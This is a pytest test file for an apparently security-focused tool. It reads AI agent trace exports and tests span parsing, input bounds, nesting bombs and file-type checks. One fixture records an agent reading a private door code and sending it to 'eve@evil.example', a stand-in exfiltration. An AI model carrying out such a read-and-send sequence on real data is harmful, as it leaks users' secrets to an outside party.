"""Bounded reads of trace exports and the span shapes they accept (spec 209)."""

from __future__ import annotations

import asyncio
import json
import os
import sys
from contextlib import contextmanager
from pathlib import Path
from typing import TYPE_CHECKING, Any

import pytest

from ziran.application.calibration import inputs
from ziran.domain.entities.trace import ExportReading
from ziran.domain.ports.trace_ingestor import ExportError
from ziran.infrastructure.trace_ingestors import export_file
from ziran.infrastructure.trace_ingestors.langfuse_ingestor import LangfuseIngestor
from ziran.infrastructure.trace_ingestors.langsmith_ingestor import LangSmithIngestor
from ziran.infrastructure.trace_ingestors.otel_ingestor import OTelIngestor

if TYPE_CHECKING:
    from ziran.domain.entities.trace import ToolCallEvent
    from ziran.domain.ports.trace_ingestor import TraceIngestor

pytestmark = pytest.mark.unit

START = "1766000000000000000"
FIXTURES = Path(__file__).parent.parent / "fixtures"
NOTE = "Door code for the archive: 4471"


def _text(value: str) -> dict[str, Any]:
    return {"stringValue": value}


def _span(attributes: dict[str, Any], **extra: Any) -> dict[str, Any]:
    rows = [{"key": k, "value": v} for k, v in attributes.items()]
    span = {"traceId": "a" * 32, "spanId": "b" * 16, "name": "span", "startTimeUnixNano": START}
    return {**span, "attributes": rows, **extra}


def _genai(name: str = "send_email", **extra: Any) -> dict[str, Any]:
    return _span({"gen_ai.tool.name": _text(name)}, **extra)


def _batch(*spans: Any) -> dict[str, Any]:
    return {"resourceSpans": [{"scopeSpans": [{"spans": list(spans)}]}]}


def _read(ingestor: TraceIngestor, path: Path, content: str) -> list[ToolCallEvent]:
    path.write_text(content)
    sessions = asyncio.run(ingestor.ingest(path))
    return [call for session in sessions for call in session.tool_calls]


@pytest.fixture
def path(tmp_path: Path) -> Path:
    return tmp_path / "export.json"


# ── OTLP shapes ──────────────────────────────────────────────────────


@pytest.mark.parametrize("indent", [None, 2])
def test_one_otlp_object_reads_like_one_per_line(path: Path, indent: int | None) -> None:
    whole = json.dumps(_batch(_genai("a"), _genai("b", spanId="c" * 16)), indent=indent)
    lines = "\n".join(json.dumps(_batch(s)) for s in (_genai("a"), _genai("b", spanId="c" * 16)))
    for content in (whole, lines):
        calls = _read(OTelIngestor(), path, content)
        assert [c.tool_name for c in calls] == ["a", "b"]
        assert {c.trace_id for c in calls} == {"a" * 32}


def test_genai_arguments_as_text_or_structured(path: Path) -> None:
    structured = {
        "kvlistValue": {
            "values": [
                {"key": "to", "value": _text("x@y.example")},
                {"key": "cc", "value": {"arrayValue": {"values": [_text("z@y.example")]}}},
            ]
        }
    }
    for value in (_text('{"to": "x@y.example", "cc": ["z@y.example"]}'), structured):
        span = _span(
            {
                "gen_ai.operation.name": _text("execute_tool"),
                "gen_ai.tool.name": _text("send_email"),
                "gen_ai.tool.call.arguments": value,
                "gen_ai.tool.call.result": _text("sent"),
            }
        )
        [call] = _read(OTelIngestor(), path, json.dumps(_batch(span)))
        assert call.arguments == {"to": "x@y.example", "cc": ["z@y.example"]}
        assert call.result == "sent"
        assert call.executed


def test_only_an_openinference_tool_span_is_a_call(path: Path) -> None:
    def span(kind: str, **more: Any) -> dict[str, Any]:
        attributes = {"openinference.span.kind": _text(kind), "input.value": _text('{"q": "v"}')}
        return _span({**attributes, **more})

    proposed = "llm.output_messages.0.message.tool_calls.0.tool_call.function.name"
    batch = _batch(
        span("TOOL", **{"tool.name": _text("search")}),
        span("TOOL", spanId="1" * 16),
        span("CHAIN"),
        span("LLM", **{proposed: _text("send_email")}),
    )
    calls = _read(OTelIngestor(), path, json.dumps(batch))
    assert [(c.tool_name, c.arguments) for c in calls] == [
        ("search", {"q": "v"}),
        ("span", {"q": "v"}),  # no tool.name: the span's own name
    ]


@pytest.mark.parametrize("library", ["ai-sdk", "mastra"])
def test_spans_a_typescript_agent_wrote(library: str) -> None:
    """One request to each agent of examples/33-typescript-agents, as its library exported it."""
    ingestor = OTelIngestor()
    spans = FIXTURES / f"typescript_agents/{library}.jsonl"
    [session] = asyncio.run(ingestor.ingest(spans))
    read, sent = session.tool_calls
    assert (read.tool_name, read.arguments, read.result) == ("read_note", {}, NOTE)
    assert (sent.tool_name, sent.result) == ("send_message", "sent")
    assert sent.arguments == {"to": "eve@evil.example", "body": NOTE}
    for call in (read, sent):
        assert call.executed
        assert call.trace_id == "0af7651916cd43dd8448eb211c80319c"
        assert call.entry_parent_id == "b7ad6b7169203331"  # the traceparent of the request
    assert ingestor.reading is not None and ingestor.reading.skipped == 0


def test_a_span_of_another_operation_is_not_an_executed_call(path: Path) -> None:
    span = _span({"gen_ai.tool.name": _text("x"), "gen_ai.operation.name": _text("chat")})
    [call] = _read(OTelIngestor(), path, json.dumps(_batch(span)))
    assert not call.executed


def test_text_arguments_are_kept_beside_the_empty_dict(path: Path) -> None:
    span = _span({"gen_ai.tool.name": _text("x"), "gen_ai.tool.arguments": _text("plain text")})
    [call] = _read(OTelIngestor(), path, json.dumps(_batch(span)))
    assert (call.arguments, call.raw_arguments) == ({}, "plain text")


# ── One bad part never costs the rest ────────────────────────────────


@pytest.mark.parametrize(
    "bad",
    [
        "a string",
        None,
        7,
        {"attributes": "x"},
        {"attributes": [3]},
        {"attributes": [{"key": "gen_ai.tool.name", "value": "bare"}], "traceId": "t"},
        _genai(startTimeUnixNano="soon"),
        _genai(startTimeUnixNano="9" * 40),
        _genai(startTimeUnixNano="9" * 5000),
        _genai(endTimeUnixNano="later"),
        _genai(spanId={"a": 1}),
        _genai(traceId=None),  # in no session and no trace
    ],
)
def test_a_bad_span_is_skipped_alone_and_counted(path: Path, bad: Any) -> None:
    ingestor = OTelIngestor()
    calls = _read(ingestor, path, json.dumps(_batch(bad, _genai("good"))))
    assert [c.tool_name for c in calls] == ["good"]
    assert ingestor.reading is not None
    assert ingestor.reading.skipped == 1


@pytest.mark.parametrize(
    "outer",
    [
        {"resourceSpans": "x"},
        {"resourceSpans": ["x"]},
        {"resourceSpans": [{"scopeSpans": 3}]},
        {"resourceSpans": [{"resource": "x"}]},
        {"resourceSpans": [{"scopeSpans": [{"spans": {}}]}]},
        [],
        3,
    ],
)
def test_a_bad_batch_is_skipped_alone(path: Path, outer: Any) -> None:
    ingestor = OTelIngestor()
    content = json.dumps(outer) + "\n{broken\n" + json.dumps(_batch(_genai("good")))
    assert [c.tool_name for c in _read(ingestor, path, content)] == ["good"]
    assert ingestor.reading is not None
    assert ingestor.reading.skipped == 2


@pytest.mark.parametrize(("bad", "clean"), [("a\ud800", "a\\ud800"), ("\udfffb", "\\udfffb")])
def test_a_lone_surrogate_is_spelled_as_its_escape(path: Path, bad: str, clean: str) -> None:
    """JSON can hold one, a UTF-8 report cannot: it would end the scan when it is written."""
    arguments = _text(json.dumps({bad: [{bad: bad}]}))
    span = _span({"gen_ai.tool.name": _text(bad), "gen_ai.tool.arguments": arguments})
    [call] = _read(OTelIngestor(), path, json.dumps(_batch({**span, "traceId": bad})))
    assert (call.tool_name, call.trace_id) == (clean, clean)
    assert call.arguments == {clean: [{clean: clean}]}


def test_a_byte_that_is_no_utf8_costs_only_its_character(path: Path) -> None:
    good, bad = (json.dumps(_batch(_genai(n))).encode() for n in ("good", "bXd"))
    path.write_bytes(b"\xef\xbb\xbf" + good + b"\n" + bad.replace(b"X", b"\xff"))
    [session] = asyncio.run(OTelIngestor().ingest(path))
    assert [c.tool_name for c in session.tool_calls] == ["good", "b\ufffdd"]


# ── The request a call continues ─────────────────────────────────────


def _entries(path: Path, *spans: tuple[str, str | None]) -> dict[str | None, str | None]:
    rows = [_genai(f"t{i}", spanId=i, parentSpanId=parent) for i, parent in spans]
    calls = _read(OTelIngestor(), path, json.dumps(_batch(*rows)))
    return {call.span_id: call.entry_parent_id for call in calls}


def test_a_call_names_the_first_span_the_export_does_not_hold(path: Path) -> None:
    found = _entries(path, ("c", "b"), ("b", "a"), ("a", "sent"), ("x", "gone"), ("r", None))
    assert found == {"a": "sent", "b": "sent", "c": "sent", "x": "gone", "r": None}


def test_spans_that_are_their_own_ancestors_name_none(path: Path) -> None:
    found = _entries(path, ("a", "b"), ("b", "a"), ("c", "b"), ("s", "s"))
    assert found == dict.fromkeys("abcs")


def test_langfuse_and_langsmith_calls_name_it_too(path: Path) -> None:
    row = {"traceId": "t", "trace_id": "t", "name": "x", "type": "TOOL", "run_type": "tool"}
    row |= {"startTime": "2026-01-01T00:00:00Z", "start_time": "2026-01-01T00:00:00"}
    parent = {"parentObservationId": "sent", "parent_run_id": "sent"}
    child = {"parentObservationId": "1", "parent_run_id": "1"}
    content = json.dumps([{**row, "id": "2", **child}, {**row, "id": "1", **parent}])
    for ingestor in (LangfuseIngestor(), LangSmithIngestor()):
        assert {c.entry_parent_id for c in _read(ingestor, path, content)} == {"sent"}


# ── Bounds ───────────────────────────────────────────────────────────


@pytest.mark.parametrize(
    ("bound", "limit", "names"),
    [("MAX_BYTES", 700, "bytes"), ("MAX_LINES", 2, "lines"), ("MAX_SPANS", 2, "spans")],
)
def test_a_read_past_a_bound_is_cut_and_says_so(
    path: Path, monkeypatch: pytest.MonkeyPatch, bound: str, limit: int, names: str
) -> None:
    lines = [json.dumps(_batch(_genai(f"t{i}", spanId=f"{i:016x}"))) for i in range(5)]
    whole = OTelIngestor()
    assert len(_read(whole, path, "\n".join(lines))) == 5
    assert whole.reading is not None
    assert (whole.reading.cut, whole.reading.skipped, whole.reading.spans) == (None, 0, 5)

    monkeypatch.setattr(export_file, bound, limit)
    assert len(_read(whole, path, "\n".join(lines))) == 5  # only a read for evidence is bounded
    ingestor = OTelIngestor()
    ingestor.bounded = True
    assert [c.tool_name for c in _read(ingestor, path, "\n".join(lines))] == ["t0", "t1"]
    assert ingestor.reading is not None
    assert ingestor.reading.cut == f"{limit} {names}"


@pytest.mark.parametrize("ingestor", [LangfuseIngestor(), LangSmithIngestor()])
def test_every_file_reader_keeps_the_span_bound_for_evidence_only(
    path: Path, monkeypatch: pytest.MonkeyPatch, ingestor: TraceIngestor
) -> None:
    monkeypatch.setattr(export_file, "MAX_SPANS", 2)
    at = {"startTime": "2026-01-01T00:00:00Z", "start_time": "2026-01-01T00:00:00"}
    row = {"traceId": "t", "trace_id": "t", "type": "TOOL", "run_type": "tool", "name": "x", **at}
    content = json.dumps([{**row, "id": str(i)} for i in range(5)])
    for bounded, count, cut in ((False, 5, None), (True, 2, "2 spans")):
        ingestor.bounded = bounded
        assert len(_read(ingestor, path, content)) == count
        assert ingestor.reading is not None
        assert ingestor.reading.cut == cut


@pytest.mark.parametrize("depth", [export_file.MAX_DEPTH + 1, 100_000])
def test_arguments_past_the_depth_bound_are_left_out(path: Path, depth: int) -> None:
    bomb = '{"a":' + "[" * depth + "]" * depth + "}"
    ingestor = OTelIngestor()
    ingestor.bounded = True
    span = _span({"gen_ai.tool.name": _text("x"), "gen_ai.tool.arguments": _text(bomb)})
    [call] = _read(ingestor, path, json.dumps(_batch(span)))
    assert (call.arguments, call.raw_arguments) == ({}, None)
    assert ingestor.reading is not None
    assert ingestor.reading.skipped == 1


def test_arguments_no_parser_can_nest_keep_the_call_and_are_counted(path: Path) -> None:
    bomb = '{"a":' + "[" * 200_000 + "]" * 200_000 + "}"
    ingestor = OTelIngestor()
    span = _span({"gen_ai.tool.name": _text("x"), "gen_ai.tool.arguments": _text(bomb)})
    [call] = _read(ingestor, path, json.dumps(_batch(span)))
    assert (call.tool_name, call.arguments, call.raw_arguments) == ("x", {}, None)
    assert ingestor.reading is not None
    assert ingestor.reading.skipped == 1


def test_only_a_read_for_evidence_has_the_depth_bound(path: Path) -> None:
    """As develop read it before spec 209, deeper than Python's stack where the parser is: on
    3.11 it stops with the stack, at 1,000, which the test above covers."""
    depth = 5000 if sys.version_info >= (3, 12) else 500
    text = '{"a":' + "[" * depth + '"\\ud800"' + "]" * depth + "}"
    ingestor = OTelIngestor()
    span = _span({"gen_ai.tool.name": _text("x"), "gen_ai.tool.arguments": _text(text)})
    [call] = _read(ingestor, path, json.dumps(_batch(span)))
    value = call.arguments["a"]
    while isinstance(value, list):
        [value] = value
    assert value == "\\ud800"
    assert ingestor.reading is not None
    assert ingestor.reading.skipped == 0


@pytest.mark.parametrize("bad", [{"kvlistValue": 3}, {"arrayValue": {"values": [None]}}])
def test_malformed_structured_arguments_keep_the_call(path: Path, bad: Any) -> None:
    ingestor = OTelIngestor()
    span = _span({"gen_ai.tool.name": _text("x"), "gen_ai.tool.arguments": bad})
    [call] = _read(ingestor, path, json.dumps(_batch(span)))
    assert (call.tool_name, call.arguments) == ("x", {})
    assert ingestor.reading is not None
    assert ingestor.reading.skipped == 1


def test_structured_arguments_past_the_depth_bound_are_left_out(path: Path) -> None:
    value: dict[str, Any] = _text("x")
    for _ in range(export_file.MAX_DEPTH + 2):
        value = {"arrayValue": {"values": [value]}}
    bad = _span({"gen_ai.tool.name": _text("x"), "gen_ai.tool.arguments": value})
    ingestor = OTelIngestor()
    [call, good] = _read(ingestor, path, json.dumps(_batch(bad, _genai("good"))))
    assert (call.tool_name, call.arguments, good.tool_name) == ("x", {}, "good")
    assert ingestor.reading is not None
    assert ingestor.reading.skipped == 1


def test_long_text_arguments_are_left_out(path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(export_file, "MAX_ARGUMENT_CHARS", 10)
    ingestor = OTelIngestor()
    span = _span({"gen_ai.tool.name": _text("x"), "gen_ai.tool.arguments": _text("y" * 11)})
    [call] = _read(ingestor, path, json.dumps(_batch(span)))
    assert call.raw_arguments == "y" * 11
    ingestor.bounded = True
    [call] = _read(ingestor, path, json.dumps(_batch(span)))
    assert call.raw_arguments is None
    assert ingestor.reading is not None
    assert ingestor.reading.skipped == 1


def test_a_whole_document_bomb_is_malformed(path: Path) -> None:
    with pytest.raises(ExportError, match="No valid"):
        _read(OTelIngestor(), path, "[" * 200_000 + "]" * 200_000)


def test_one_document_past_the_size_bound_names_the_bound(
    path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(export_file, "MAX_BYTES", 40)
    ingestor = LangfuseIngestor()
    ingestor.bounded = True
    with pytest.raises(ExportError, match=r"No valid JSON .* the read stopped at 40 bytes"):
        _read(ingestor, path, json.dumps([{"name": "x" * 50}]))


def test_keys_that_read_the_same_once_cleaned_all_stay(path: Path) -> None:
    text = json.dumps({"\ud800": "one", "\\ud800": "two", "\\ud800 (1)": "three"})
    span = _span({"gen_ai.tool.name": _text("x"), "gen_ai.tool.arguments": _text(text)})
    [call] = _read(OTelIngestor(), path, json.dumps(_batch(span)))
    assert sorted(call.arguments.values()) == ["one", "three", "two"]
    assert "\\ud800" in call.arguments


def test_a_fifo_is_refused_before_it_is_opened(tmp_path: Path) -> None:
    fifo = tmp_path / "fifo"
    os.mkfifo(fifo)
    for ingestor in (OTelIngestor(), LangfuseIngestor(), LangSmithIngestor()):
        with pytest.raises(ExportError, match="Not a regular file"):
            asyncio.run(ingestor.ingest(fifo))


def test_a_fifo_put_in_place_of_the_file_is_not_waited_for(
    path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Swapped in after the path was checked: the open file is what counts."""
    path.write_text("{}")
    real = os.open

    def swapped(name: Any, flags: int, *args: Any, **more: Any) -> int:
        if Path(name) == path:
            assert flags & os.O_NONBLOCK, "would wait for a writer"
            path.unlink()
            os.mkfifo(path)
        return real(name, flags, *args, **more)

    monkeypatch.setattr(os, "open", swapped)
    with pytest.raises(ExportError, match="Not a regular file"):
        asyncio.run(OTelIngestor().ingest(path))


def test_a_link_and_a_deleted_file_on_a_descriptor_are_read(path: Path, tmp_path: Path) -> None:
    """A shell's here-string over the size of a pipe is a deleted regular file."""
    path.write_text(json.dumps(_batch(_span({"gen_ai.tool.name": _text("x")}))))
    link = tmp_path / "link"
    link.symlink_to(path)
    [session] = asyncio.run(OTelIngestor().ingest(link))
    assert len(session.tool_calls) == 1
    with path.open() as handle:
        path.unlink()
        [session] = asyncio.run(OTelIngestor().ingest(Path(f"/dev/fd/{handle.fileno()}")))
    assert len(session.tool_calls) == 1


def test_a_link_put_in_place_of_a_file_is_refused_unless_followed(
    path: Path, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    other = tmp_path / "other"
    other.write_text("secret")
    real = os.open

    def swapped(name: Any, flags: int, *args: Any, **more: Any) -> int:
        path.unlink()
        path.symlink_to(other)
        return real(name, flags, *args, **more)

    path.write_text("{}")
    monkeypatch.setattr(os, "open", swapped)
    with pytest.raises(inputs.InputError, match="Cannot read"), inputs.regular_file(path):
        pass


@pytest.mark.parametrize("operator", [False, True])
def test_a_large_file_is_read_to_the_limit_only(
    path: Path, monkeypatch: pytest.MonkeyPatch, operator: bool
) -> None:
    path.write_bytes(b" " * 10_000)
    read: list[int] = []
    module: Any = inputs if operator else export_file
    real = module.regular_file

    @contextmanager
    def watched(path: Path, **more: Any) -> Any:
        with real(path, **more) as stream:
            yield stream
            read.append(stream.tell())

    monkeypatch.setattr(module, "regular_file", watched)
    if operator:
        with pytest.raises(inputs.InputError, match="Larger than"):
            inputs.read_operator_file(path, 100)
    else:
        monkeypatch.setattr(export_file, "MAX_BYTES", 100)
        assert list(export_file.read_documents(path, ExportReading(bounded=True))) == []
    assert read == [101]


def test_a_pipe_on_a_descriptor_is_refused_as_what_it_is() -> None:
    read, write = os.pipe()
    try:
        with pytest.raises(ExportError, match="Not a regular file"):
            asyncio.run(OTelIngestor().ingest(Path(f"/dev/fd/{read}")))
    finally:
        os.close(read)
        os.close(write)


# ── Langfuse and LangSmith ───────────────────────────────────────────


def test_langfuse_observations_on_their_own(path: Path) -> None:
    row = {"traceId": "t1", "startTime": "2026-12-22T10:00:00Z", "input": '{"to": "x"}'}
    rows = [
        {**row, "id": "1", "type": "TOOL", "name": "send_email"},
        {**row, "id": "2", "type": "SPAN", "name": "handle_request"},
        {**row, "id": "3", "type": "GENERATION", "name": "llm"},
        {**row, "id": "4", "type": "TOOL", "name": "late", "startTime": "soon"},
        "junk",
    ]
    shapes = (json.dumps(rows), "\n".join(map(json.dumps, rows)), json.dumps({"data": rows}))
    for content in shapes:
        ingestor = LangfuseIngestor()
        calls = _read(ingestor, path, content)
        assert [(c.tool_name, c.executed, c.trace_id) for c in calls] == [
            ("send_email", True, "t1"),
            ("handle_request", False, "t1"),  # any step: its input can be the prompt itself
        ]
        assert calls[0].arguments == {"to": "x"}
        assert ingestor.reading.skipped == 2


def _observation(**extra: Any) -> dict[str, Any]:
    start = "2026-01-01T00:00:00Z"
    return {"id": "o", "type": "TOOL", "name": "good", "startTime": start, **extra}


@pytest.mark.parametrize(
    "bad", [3, {"name": None}, {"startTime": None}, {"startTime": "soon"}, {"id": 5}]
)
def test_a_bad_langfuse_observation_is_skipped_alone(path: Path, bad: Any) -> None:
    ingestor = LangfuseIngestor()
    first = _observation(**bad) if isinstance(bad, dict) else bad
    trace = {"id": "t", "observations": [first, _observation()]}
    assert len(_read(ingestor, path, json.dumps([trace]))) == 1
    assert ingestor.reading.skipped == 1


def test_a_bad_langfuse_trace_time_keeps_the_calls(path: Path) -> None:
    ingestor = LangfuseIngestor()
    trace = {"id": "t", "startTime": "soon", "observations": [_observation()]}
    assert len(_read(ingestor, path, json.dumps([trace]))) == 1
    assert ingestor.reading.skipped == 1


@pytest.mark.parametrize("bad", [3, {"name": None}, {"start_time": "soon"}, {"id": 5}])
def test_a_bad_langsmith_run_is_skipped_alone(path: Path, bad: Any) -> None:
    good = {"id": "r", "trace_id": "t", "run_type": "tool", "name": "good"}
    good["start_time"] = "2026-01-01T00:00:00"
    ingestor = LangSmithIngestor()
    first = {**good, **bad} if isinstance(bad, dict) else bad
    assert len(_read(ingestor, path, json.dumps([first, good]))) == 1
    assert ingestor.reading is not None
    assert ingestor.reading.skipped == 1


def test_langsmith_tool_runs(path: Path) -> None:
    run = {
        "id": "r1",
        "trace_id": "df570c03-5a03-4cea-8df0-c162d05127ac",
        "run_type": "tool",
        "name": "send_email",
        "start_time": "2026-12-22T10:00:00.090000",
        "inputs": {"to": "x"},
        "outputs": {"output": "sent"},
    }
    rows = [
        run,
        {**run, "id": "r0", "run_type": "TOOL", "start_time": "2026-12-22T09:00:00", "name": "a"},
        {**run, "run_type": "chain"},
        {**run, "name": None},
    ]
    shapes = (json.dumps(rows), "\n".join(map(json.dumps, rows)), json.dumps({"runs": rows}))
    for content in shapes:
        ingestor = LangSmithIngestor()
        calls = _read(ingestor, path, content)
        assert [c.tool_name for c in calls] == ["a", "send_email"]
        assert calls[1].arguments == {"to": "x"}
        assert calls[1].trace_id == run["trace_id"]
        assert ingestor.reading is not None
        assert ingestor.reading.skipped == 1


@pytest.mark.parametrize("ingestor", [LangfuseIngestor(), LangSmithIngestor()])
def test_an_empty_json_export_is_an_error(path: Path, ingestor: TraceIngestor) -> None:
    with pytest.raises(ExportError, match="is empty"):
        _read(ingestor, path, " \n")
